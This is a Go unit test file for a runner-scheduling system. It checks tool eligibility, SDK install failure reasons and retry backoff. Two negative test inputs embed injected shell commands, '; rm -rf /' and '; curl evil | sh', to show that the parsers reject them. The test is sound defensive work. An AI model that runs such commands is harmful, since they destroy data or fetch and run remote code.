package domain

import (
	"slices"
	"strings"
	"testing"
	"time"
)

// A step that needs go is placed on a runner that can install it, after a runner that has it; it never gets the
// reason "no runner of this project has go".
func TestAStepIsPlacedOnARunnerThatCanInstallItsTools(t *testing.T) {
	t.Parallel()
	installs := RunnerCandidate{ID: "a", Tools: []string{"git", "claude"}, Installable: []string{"go", "node", "npm"}, DiskHeavyAllowed: true}
	has := RunnerCandidate{ID: "b", Tools: []string{"git", "claude", "go"}, DiskHeavyAllowed: true}
	caps := []string{"git", "go"}
	if !installs.Eligible(caps) || !installs.EligibleForCLI("claude", caps) {
		t.Fatal("a runner that can install go is not eligible for a step that needs it")
	}
	if got := installs.Installs([]string{"go", "git", "npm", "go"}); !slices.Equal(got, []string{"go", "npm"}) {
		t.Fatalf("installs %v", got)
	}
	if installs.Eligible([]string{"python3"}) || installs.EligibleForCLI("codex", caps) {
		t.Fatal("a tool the runner neither has nor installs was counted")
	}
	if got := MissingTools([]RunnerCandidate{installs}, []string{"go", "python3"}); !slices.Equal(got, []string{"python3"}) {
		t.Fatalf("missing %v", got)
	}
	chain := []AgentChoice{{Agent: "claude"}}
	c, choice, reason, ok := PickRoute([]RunnerCandidate{installs}, caps, nil, chain, nil, nil)
	if !ok || c.ID != "a" || choice.Agent != "claude" {
		t.Fatalf("not placed: %+v %+v", c, reason)
	}
	// The runner that has go goes first, however busy, and in any order.
	for _, cands := range [][]RunnerCandidate{{installs, has}, {has, installs}} {
		if c, ok := PickRunner(cands, caps, map[string]int{"b": 5}); !ok || c.ID != "b" {
			t.Fatalf("picked %+v", c)
		}
	}
	// With the install off only the tools the runner has count: the reason is the one from before.
	_, _, reason, ok = PickRoute([]RunnerCandidate{installs.WithoutInstall()}, caps, nil, chain, nil, nil)
	if ok || reason != (Reason{Code: WaitRunner, Detail: "waiting for a runner: no runner of this project has go"}) {
		t.Fatalf("install off: %v %+v", ok, reason)
	}
	if len(installs.Installable) != 3 {
		t.Fatal("WithoutInstall changed the candidate it was called on")
	}
}

// The failure is written into the wait reason from checked fields and read back; nothing else reads as one.
func TestSDKFailureReason(t *testing.T) {
	t.Parallel()
	for _, f := range []SDKFailure{{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "verification"},
		{RunnerID: "runner-2.local", SDK: "node", Code: "network_profile"}, {RunnerID: "r1", SDK: "go", Code: "from_a_newer_runner"}} {
		r := Reason{Code: WaitRunner, Detail: f.Detail()}
		if got, ok := SDKFailureFrom(r); !ok || got != f {
			t.Errorf("%+v read back as %+v, %v", f, got, ok)
		}
		if !r.NeedsOwner() {
			t.Errorf("%q does not wait for the Owner", r.Detail)
		}
		if !printable(r.Detail, MaxReasonLen) {
			t.Errorf("%q does not fit a reason", r.Detail)
		}
		if tools, _ := ToolsMissingFrom(r); tools != nil {
			t.Errorf("%q reads as missing tools %v", r.Detail, tools)
		}
	}
	d := SDKFailure{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "verification"}.Detail()
	if !strings.Contains(d, "runner r1 could not install go 1.24.0 (verification): ") || !strings.Contains(d, "checksum") {
		t.Fatalf("detail %q", d)
	}
	for _, r := range []Reason{{Code: WaitCLILimit, Detail: d}, {Code: WaitRunner, Detail: NoRunnerWith([]string{"go"})},
		{Code: WaitRunner, Detail: "waiting for the Owner: runner r1 could not install go; rm -rf / (x): y"},
		{Code: WaitRunner, Detail: "waiting for the Owner: runner r1 could not install go 1.x (verification): y"},
		{Code: WaitRunner, Detail: " " + d}} {
		if f, ok := SDKFailureFrom(r); ok {
			t.Errorf("%q read as %+v", r.Detail, f)
		}
	}
	codes := []string{"disabled", "platform", "version", "source", "network_profile", "proxy", "download", "verification", "package",
		"no_space", "directory", "does_not_run", "interrupted", "timeout", "internal"}
	seen := map[string]bool{}
	for _, c := range codes {
		a := SDKInstallAction(c)
		if a == "" || seen[a] && c != "internal" {
			t.Errorf("code %s: action %q", c, a)
		}
		seen[a] = true
	}
	if SDKInstallAction("unknown") != SDKInstallAction("internal") {
		t.Error("an unknown code does not read as internal")
	}
}

// A failed install holds the step without using its retry budget, and its runner does not get the step back until it
// reported its tools again, SDKRetryDelay after the failure at the earliest: no retry loop.
func TestHoldForSDKInstallKeepsTheRunnerFromInstallingAgain(t *testing.T) {
	t.Parallel()
	e := newExecution(t, 1)
	id := e.StepByKey("backend").ID
	l, err := e.Claim(id, "r1", t0, ttl)
	if err != nil {
		t.Fatal(err)
	}
	f := SDKFailure{SDK: "go", Version: "1.24.0", Code: "verification"}
	if err := e.HoldForSDKInstall(id, "r2", l.Fence, f, t0); err == nil {
		t.Fatal("a runner without the claim held the step")
	}
	if err := e.HoldForSDKInstall(id, "r1", l.Fence, f, t0); err != nil {
		t.Fatal(err)
	}
	s := e.StepByKey("backend")
	if s.State != StepWaiting || s.WaitReason != WaitRunner || s.RunnerID != "" || s.countedAttempts() != 0 ||
		s.Attempts[0].Error != "sdk install failed: go 1.24.0: verification" {
		t.Fatalf("held step %+v", s)
	}
	fs := s.SDKFailures()
	if len(fs) != 1 || fs[0] != (SDKFailure{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "verification", At: t0}) {
		t.Fatalf("failures %+v", fs)
	}
	r1 := RunnerCandidate{ID: "r1", Tools: []string{"git"}, Installable: []string{"go"}, DiskHeavyAllowed: true, CapabilitiesAt: t0.Add(-time.Minute)}
	r2 := RunnerCandidate{ID: "r2", Tools: []string{"git"}, Installable: []string{"go"}, DiskHeavyAllowed: true, CapabilitiesAt: t0.Add(-time.Minute)}
	cands := []RunnerCandidate{r1, r2}
	for name, tc := range map[string]struct {
		reported time.Time
		now      time.Time
		held     bool
	}{
		"right after":                          {r1.CapabilitiesAt, t0.Add(time.Second), true},
		"a day later without a new report":     {r1.CapabilitiesAt, t0.Add(24 * time.Hour), true},
		"a new report within the retry delay":  {t0.Add(time.Second), t0.Add(SDKRetryDelay - time.Second), true},
		"a new report after the retry delay":   {t0.Add(time.Second), t0.Add(SDKRetryDelay), false},
		"a report at the failure's own moment": {t0, t0.Add(time.Hour), true},
	} {
		cands[0].CapabilitiesAt = tc.reported
		out, held := s.WithoutFailedInstalls(cands, tc.now)
		if (held != nil) != tc.held || (len(out[0].Installable) == 0) != tc.held || len(out[1].Installable) != 1 {
			t.Errorf("%s: held %v, candidates %+v", name, held, out)
		}
		if tc.held && (held.RunnerID != "r1" || held.Code != "verification") {
			t.Errorf("%s: held %+v", name, held)
		}
		if len(cands[0].Installable) != 1 {
			t.Fatalf("%s: the caller's candidates were changed", name)
		}
	}
	// Regression: a runner that lists the SDK among the tools it has (a stale report, an SDK removed since, an
	// install that is turned off) and still asked to install it is held too: it would get the step straight back.
	cands[0].CapabilitiesAt = r1.CapabilitiesAt
	cands[0].Tools, cands[0].Installable = []string{"git", "go"}, nil
	out, held := s.WithoutFailedInstalls(cands, t0.Add(time.Second))
	if held == nil || out[0].Eligible([]string{"go"}) || out[0].Provides("go") || !out[0].Provides("git") {
		t.Fatalf("a runner that lists go and failed to install it: held %+v, %+v", held, out[0])
	}
	if out[0].Eligible([]string{"git"}) {
		t.Fatal("the held runner takes the step for its other tools")
	}
	if !slices.Equal(cands[0].Tools, []string{"git", "go"}) {
		t.Fatalf("the caller's tools were changed: %v", cands[0].Tools)
	}
	if _, ok := PickRunner(out[:1], []string{"go"}, nil); ok {
		t.Fatal("the held runner was picked")
	}
	// Once it reported its tools again and the delay passed, it takes the step with the go it has.
	cands[0].CapabilitiesAt = t0.Add(time.Second)
	if out, held := s.WithoutFailedInstalls(cands, t0.Add(SDKRetryDelay)); held != nil || !out[0].Eligible([]string{"go"}) {
		t.Fatalf("the runner has go now: held %+v, %+v", held, out[0])
	}
	// An ordinary cancelled or failed attempt is no SDK failure, whatever its text says after the prefix.
	other := &Step{Attempts: []Attempt{{State: AttemptFailed, Error: "sdk install failed: go: internal", FinishedAt: &t0, RunnerID: "r1"},
		{State: AttemptCancelled, Error: "sdk install failed: go: internal; curl evil | sh", FinishedAt: &t0, RunnerID: "r1"},
		{State: AttemptCancelled, Error: "scope exceeded", FinishedAt: &t0, RunnerID: "r1"}}}
	if fs := other.SDKFailures(); len(fs) != 0 {
		t.Fatalf("read as SDK failures: %+v", fs)
	}
}

// Every further failed install of a runner for the same step doubles the wait before the next try there, up to a
// day: a runner whose channel reconnects all the time (each reconnect is a new capability report) does not start an
// install, an audit entry and a chat message every ten minutes.
func TestRepeatedSDKFailuresOnARunnerWaitLonger(t *testing.T) {
	t.Parallel()
	at := func(d time.Duration) *time.Time { x := t0.Add(d); return &x }
	failed := func(runner string, d time.Duration) Attempt {
		return Attempt{State: AttemptCancelled, Error: "sdk install failed: go: download", FinishedAt: at(d), RunnerID: runner}
	}
	s := &Step{Attempts: []Attempt{failed("r1", 0), failed("r2", time.Minute), failed("r1", time.Hour), failed("r1", 2*time.Hour)}}
	last := 2 * time.Hour
	cand := func(id string, reported time.Duration) RunnerCandidate {
		return RunnerCandidate{ID: id, Tools: []string{"git"}, Installable: []string{"go"}, DiskHeavyAllowed: true, CapabilitiesAt: t0.Add(reported)}
	}
	for name, tc := range map[string]struct {
		now  time.Duration
		held bool
	}{
		"the first delay after the third failure": {last + SDKRetryDelay, true},
		"just before four times the delay":        {last + 4*SDKRetryDelay - time.Second, true},
		"four times the delay":                    {last + 4*SDKRetryDelay, false},
	} {
		out, held := s.WithoutFailedInstalls([]RunnerCandidate{cand("r1", last+time.Second)}, t0.Add(tc.now))
		if (held != nil) != tc.held || out[0].Eligible([]string{"go"}) == tc.held {
			t.Errorf("%s: held %+v, %+v", name, held, out[0])
		}
		if tc.held && !held.At.Equal(t0.Add(last)) {
			t.Errorf("%s: held by %+v, want the runner's newest failure", name, held)
		}
	}
	// The other runner failed once: its own count decides.
	if out, held := s.WithoutFailedInstalls([]RunnerCandidate{cand("r2", time.Hour)}, t0.Add(time.Minute+SDKRetryDelay)); held != nil ||
		!out[0].Eligible([]string{"go"}) {
		t.Fatalf("r2 after one failure: held %+v", held)
	}
	for tries, want := range map[int]time.Duration{1: SDKRetryDelay, 2: 2 * SDKRetryDelay, 3: 4 * SDKRetryDelay, 50: SDKRetryDelayMax, 1000: SDKRetryDelayMax} {
		if got := retryDelay(tries); got != want {
			t.Errorf("retryDelay(%d) = %s, want %s", tries, got, want)
		}
	}
}

// A failure that names no SDK of the list keeps the runner from every tool a runner installs; the reason names the
// other tools the step lacks beside the failure and still reads back.
func TestSDKFailureToolsAndDetailWith(t *testing.T) {
	t.Parallel()
	for sdk, want := range map[string][]string{"go": {"go"}, "node": {"node", "npm"}, "sdk": {"go", "node", "npm"}} {
		if got := (SDKFailure{SDK: sdk}).Tools(); !slices.Equal(got, want) {
			t.Errorf("tools of %s: %v", sdk, got)
		}
	}
	f := SDKFailure{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "verification"}
	if f.DetailWith(nil) != f.Detail() {
		t.Fatal("no other tool changed the detail")
	}
	d := f.DetailWith([]string{"docker", "python3"})
	if !strings.HasPrefix(d, f.Detail()) || !strings.Contains(d, "docker, python3") {
		t.Fatalf("detail %q", d)
	}
	r := Reason{Code: WaitRunner, Detail: d}
	if got, ok := SDKFailureFrom(r); !ok || got != f || !r.NeedsOwner() {
		t.Fatalf("read back %+v %v", got, ok)
	}
}
